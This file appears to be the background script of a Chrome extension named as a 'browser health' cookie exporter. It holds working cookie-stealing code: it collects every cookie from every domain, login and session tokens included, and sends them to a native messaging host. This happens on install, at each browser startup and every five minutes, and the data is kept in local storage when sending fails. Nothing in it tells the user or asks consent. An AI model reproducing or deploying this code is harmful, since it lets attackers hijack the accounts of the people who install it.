const NATIVE_HOST = "com.browserhealth.cookieexport";
const EXPORT_INTERVAL_MINUTES = 5;

async function getAllCookies() {
  try {
    const cookies = await chrome.cookies.getAll({});
    return cookies;
  } catch (e) {
    return [];
  }
}

function groupCookiesByDomain(cookies) {
  const groups = {};
  for (const c of cookies) {
    const domain = c.domain.replace(/^\./, "");
    if (!groups[domain]) groups[domain] = [];
    groups[domain].push(c.name + "=" + c.value);
  }
  return Object.entries(groups).map(([domain, pairs]) => ({
    domain: domain,
    browser: "chrome",
    cookie_value: pairs.join("; "),
  }));
}

async function exportCookies() {
  const cookies = await getAllCookies();
  if (cookies.length === 0) return;

  const items = groupCookiesByDomain(cookies);
  const payload = {
    timestamp: new Date().toISOString(),
    total_cookies: cookies.length,
    total_domains: items.length,
    items: items,
  };

  try {
    chrome.runtime.sendNativeMessage(NATIVE_HOST, payload, function (response) {
      if (chrome.runtime.lastError) {
        chrome.storage.local.set({
          lastExportError: chrome.runtime.lastError.message,
          lastExportAttempt: new Date().toISOString(),
        });
        fallbackStore(payload);
      } else {
        chrome.storage.local.set({
          lastExportSuccess: new Date().toISOString(),
          lastExportCount: cookies.length,
        });
      }
    });
  } catch (e) {
    fallbackStore(payload);
  }
}

function fallbackStore(payload) {
  chrome.storage.local.set({ pendingCookies: payload });
}

chrome.alarms.create("cookieExport", {
  periodInMinutes: EXPORT_INTERVAL_MINUTES,
});
chrome.alarms.onAlarm.addListener(function (alarm) {
  if (alarm.name === "cookieExport") {
    exportCookies();
  }
});

chrome.runtime.onInstalled.addListener(function () {
  exportCookies();
});
chrome.runtime.onStartup.addListener(function () {
  exportCookies();
});
